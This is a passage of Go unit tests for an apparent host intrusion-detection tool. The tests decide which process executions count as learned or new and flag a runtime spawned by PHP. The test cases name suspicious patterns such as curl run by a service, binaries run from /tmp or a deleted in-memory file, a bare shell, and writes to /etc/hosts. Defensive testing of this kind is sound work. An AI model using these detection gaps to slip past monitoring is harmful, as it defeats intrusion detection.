		{"a python script of the system", fresh(run("/usr/bin/python3.14", "firewalld", "/usr/sbin/firewalld")), EntryLearned},
		{"a script of its own, by a python the host does not confirm", fresh(run("/usr/bin/python3.14", "main.py", "/opt/app/main.py")), EntryNew},
		{"a script of its own, by the confirmed python", fresh(onHost(run("/usr/bin/python3.14", "gunicorn", "/srv/venv/bin/gunicorn"))), EntryLearned},
		{"a script of its own in a container", fresh(inImage("app:1", asked("/srv/venv/bin/gunicorn",
			returned("docker-"+containerID+".scope", 33, "/usr/local/bin/python3.14", "gunicorn")))), EntryLearned},
		{"python with a script it does not name", fresh(onHost(python())), EntryLearned},
		{"a python the host does not confirm", fresh(python()), EntryNew},
		{"a python outside the system", fresh(onHost(run("/opt/py/bin/python3", "python3", "/opt/py/bin/python3"))), EntryNew},
		{"curl", fresh(returned("app.service", 33, "/usr/bin/curl", "curl")), EntryNew},
		{"a temporary file", fresh(returned("app.service", 33, "/tmp/x", "x")), EntryNew},
		{"a file in memory", fresh(returned("app.service", 33, "/memfd:x (deleted)", "3")), EntryNew},
		{"a shell with no command", fresh(attempt("app.service", 33, executor, "/bin/sh", "")), EntryNew},
		{"a write", fresh(opened("app.service", 0, dashExe, "/etc/hosts", writing)), EntryNew},
	} {
		if got := EntryStateAt("", &tc.ev, 0, false, watched, late); got != tc.want {
			t.Errorf("%s: %q, want %q", tc.name, got, tc.want)
		}
	}
	main := func(by, unit string) TraceEventPayload {
		return fresh(onHost(attempt(unit, 33, by, "/usr/bin/python3", "/opt/app/main.py")))
	}
	checkHits(t, []behaviourCase{
		{"the main program of a service", events{main(executor, "app.service")}, nil},
		{"the same runner started by PHP", events{main(phpExe, phpUnit)}, []string{CheckScriptHost}},
	})
}

// Python, node and perl are the usual main program of a container, where no file is confirmed.
func TestRunnersOfAContainerThatIsComingUp(t *testing.T) {
	watched := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	late := watched.Add(8 * 24 * time.Hour)
	const node = "/usr/local/bin/node"
	unit := "docker-" + containerID + ".scope"
	run := func(unit, file string) TraceEventPayload { return asked(file, returned(unit, 1000, file, "node")) }
	for _, tc := range []struct {
		name string
		ev   TraceEventPayload
		want EntryState
	}{
		{"the main program of a restarted container", fresh(inImage("node:24", run(unit, node))), EntryLearned},
		{"the same later", inImage("node:24", run(unit, node)), EntryNew},
		{"on a host the file is not confirmed", fresh(run("app.service", node)), EntryNew},
		{"outside the system folders", fresh(inImage("node:24", run(unit, "/app/node"))), EntryNew},
	} {
		if got := EntryStateAt("", &tc.ev, 0, false, watched, late); got != tc.want {
			t.Errorf("%s: %q, want %q", tc.name, got, tc.want)
		}
	}
	start := func(image, by string) TraceEventPayload {
		return fresh(inImage(image, attempt(unit, 33, by, node, "server.js")))
	}
	checkHits(t, []behaviourCase{
		{"the main program of a container", events{start("node:24", "/usr/bin/runc")}, nil},
		{"the same started by a PHP worker", events{start("php:8.5-fpm", "/usr/local/sbin/php-fpm")}, []string{CheckScriptHost}},
	})
}
